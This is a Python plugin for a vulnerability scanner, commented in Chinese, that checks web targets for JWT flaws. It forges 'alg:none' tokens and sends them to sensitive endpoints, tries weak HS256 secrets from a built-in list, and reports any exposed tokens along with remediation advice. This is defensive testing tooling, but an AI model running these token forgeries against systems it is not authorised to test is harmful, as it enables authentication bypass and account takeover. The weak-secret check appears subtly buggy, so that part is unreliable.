"""JWT 安全漏洞检测 POC"""

import base64
import json
import hmac
import hashlib

from modules.poc.base import BasePOC
from utils.logger import ScanResult
from core.config import SEVERITY_HIGH, SEVERITY_MEDIUM


class JWTVulnPOC(BasePOC):
    tags = ["jwt"]
    name = "JWT 安全漏洞（弱密钥/alg:none 绕过）"
    severity = SEVERITY_HIGH
    category = "认证授权漏洞"

    # 常见弱密钥
    WEAK_SECRETS = [
        "secret", "Secret", "SECRET",
        "key", "Key", "KEY",
        "password", "123456", "jwt",
        "admin", "test", "sample",
        "mysecret", "mykey", "changeme",
        "",  # empty key
    ]

    JWT_CHECK_PATHS = [
        "/",
        "/api/auth",
        "/api/login",
        "/api/user",
        "/profile",
        "/admin",
    ]

    # 敏感端点（用于验证 alg:none 绕过是否真正生效）
    SENSITIVE_PATHS = [
        "/api/user", "/api/profile", "/api/me", "/api/account",
        "/user/info", "/profile", "/account", "/admin",
        "/api/admin", "/api/users", "/api/v1/user",
    ]

    async def check(self):
        """
        JWT 安全漏洞检测

        检测项目：
        1. alg:none 绕过（签名验证被禁用）
        2. 弱密钥暴力破解（HS256）
        3. JWT 信息泄露

        修复方案：
        1. 使用强密钥（>=256bit 随机）
        2. 禁止 alg:none
        3. 使用非对称算法（RS256）并固定公钥
        """
        import re
        target = self.target.url.rstrip("/")

        # 1. 提取 JWT token（从 Cookie / Set-Cookie / 响应体）
        jwt_candidates = []
        jwt_sources = []

        # 方法1: 从 http.cookies 中查找
        for name, value in self.http.cookies.items():
            if self._is_jwt(value):
                jwt_candidates.append(value)
                jwt_sources.append(f"Cookie({name})")

        # 方法2: 访问页面，从 Set-Cookie 和响应体中提取
        for path in self.JWT_CHECK_PATHS[:3]:
            resp = await self.http.get(f"{target}{path}")
            if not resp:
                continue
            text = resp.get("text", "")

            # Set-Cookie
            set_cookie = resp.get("headers", {}).get("set-cookie", "")
            for part in set_cookie.split(","):
                for segment in part.split(";"):
                    segment = segment.strip()
                    if "=" in segment:
                        k, v = segment.split("=", 1)
                        if self._is_jwt(v):
                            jwt_candidates.append(v)
                            jwt_sources.append(f"Set-Cookie({k})")

            # 响应体
            jwt_pattern = r"eyJ[a-zA-Z0-9_-]+\.eyJ[a-zA-Z0-9_-]+\.[a-zA-Z0-9_-]+"
            for match in re.finditer(jwt_pattern, text):
                candidate = match.group()
                if self._is_jwt(candidate):
                    jwt_candidates.append(candidate)
                    jwt_sources.append("ResponseBody")

        # 去重
        seen = set()
        unique_candidates = []
        unique_sources = []
        for token, source in zip(jwt_candidates, jwt_sources):
            if token not in seen:
                seen.add(token)
                unique_candidates.append(token)
                unique_sources.append(source)
        jwt_candidates = unique_candidates
        jwt_sources = unique_sources

        if not jwt_candidates:
            return None

        # 2. 检测 alg:none 绕过（带基线对比）
        for idx, jwt_token in enumerate(jwt_candidates[:3]):
            source = jwt_sources[idx] if idx < len(jwt_sources) else "unknown"
            try:
                # 解码 header 和 payload
                parts = jwt_token.split(".")
                if len(parts) != 3:
                    continue
                header = json.loads(base64.urlsafe_b64decode(parts[0] + "==").decode())
                payload = json.loads(base64.urlsafe_b64decode(parts[1] + "==").decode())

                # 构造 alg:none token
                header["alg"] = "none"
                new_header = base64.urlsafe_b64encode(
                    json.dumps(header).encode()
                ).rstrip(b"=").decode()
                new_payload = base64.urlsafe_b64encode(
                    json.dumps(payload).encode()
                ).rstrip(b"=").decode()
                none_token = f"{new_header}.{new_payload}."

                # 用 none_token 访问受保护端点（带基线对比）
                for path in self.SENSITIVE_PATHS:
                    test_url = f"{target}{path}"
                    # 基线：不带 token
                    base_resp = await self.http.get(test_url, headers={"Authorization": ""})
                    if not base_resp:
                        continue
                    base_status = base_resp["status"]

                    # 攻击：带伪造 token
                    resp = await self.http.get(
                        test_url,
                        headers={"Authorization": f"Bearer {none_token}"}
                    )
                    if not resp:
                        continue

                    # 伪造 token 返回 2xx 且基线返回 401/403 → 确认绕过
                    if (resp["status"] in (200, 201, 202, 204)
                            and base_status in (401, 403, 302)):
                        baseline_text = base_resp.get("text", "")
                        test_text = resp.get("text", "")
                        if baseline_text != test_text:
                            self.logger.add_result(ScanResult(
                                module="漏洞扫描",
                                name=self.name + "（alg:none 绕过）",
                                severity=SEVERITY_HIGH,
                                target=test_url,
                                detail=f"JWT alg:none 绕过成功（来源: {source}）",
                                evidence=f"伪造 JWT: {none_token[:50]}...\n"
                                        f"基线状态码: {base_status}（未授权），"
                                        f"攻击状态码: {resp['status']}（绕过成功）",
                                solution="1. 禁止 alg=none 的 token\n"
                                        "2. 使用白名单限制允许的签名算法\n"
                                        "3. 使用 RS256 等非对称算法"
                            ))
                            return True

                # 3. 弱密钥检测（HS256）
                if header.get("alg", "").upper() == "HS256":
                    for secret in self.WEAK_SECRETS[:5]:
                        try:
                            sig = hmac.new(
                                secret.encode(),
                                f"{new_header}.{new_payload}".encode(),
                                hashlib.sha256
                            ).digest()
                            sig_b64 = base64.urlsafe_b64encode(sig).rstrip(b"=").decode()
                            test_token = f"{new_header}.{new_payload}.{sig_b64}"
                            resp2 = await self.http.get(
                                test_url,
                                headers={"Authorization": f"Bearer {test_token}"}
                            )
                            if resp2 and resp2.get("status", 0) != 401:
                                self.logger.add_result(ScanResult(
                                    module="漏洞扫描",
                                    name=self.name + "（弱密钥）",
                                    severity=SEVERITY_HIGH,
                                    target=test_url,
                                    detail=f"JWT 使用弱密钥: {secret}",
                                    evidence=f"破解的密钥: {secret}\n"
                                           f"算法: {header.get('alg')}",
                                    solution="1. 更换为强密钥（>=256bit 随机字符串）\n"
                                            "2. 使用非对称算法（RS256）\n"
                                            "3. 定期轮换密钥"
                                ))
                                return True
                        except Exception:
                            continue

            except Exception:
                continue

        # 4. 信息泄露：在响应中发现 JWT 且 alg 为 none 或弱算法
        if jwt_candidates:
            self.logger.add_result(ScanResult(
                module="信息收集",
                name="JWT Token 暴露（可能存在安全漏洞）",
                severity=SEVERITY_MEDIUM,
                target=target,
                detail=f"发现 {len(jwt_candidates)} 个 JWT token（来源: {', '.join(jwt_sources[:3])}），建议人工验证",
                evidence=f"JWT Header: {self._decode_part(jwt_candidates[0].split('.')[0])}\n"
                        f"JWT Payload: {self._decode_part(jwt_candidates[0].split('.')[1])}",
                solution="请人工验证 JWT 配置是否存在上述漏洞"
            ))
            return True

        return None

    def _is_jwt(self, value: str) -> bool:
        """判断字符串是否为 JWT"""
        if not value or "." not in value:
            return False
        parts = value.split(".")
        if len(parts) != 3:
            return False
        try:
            header = self._decode_part(parts[0])
            if not header:
                return False
            h = json.loads(header)
            return "alg" in h
        except Exception:
            return False

    @staticmethod
    def _decode_part(part: str) -> str:
        """Base64 decode JWT segment"""
        try:
            padded = part + "=" * (4 - len(part) % 4)
            return base64.urlsafe_b64decode(padded).decode("utf-8")
        except Exception:
            return ""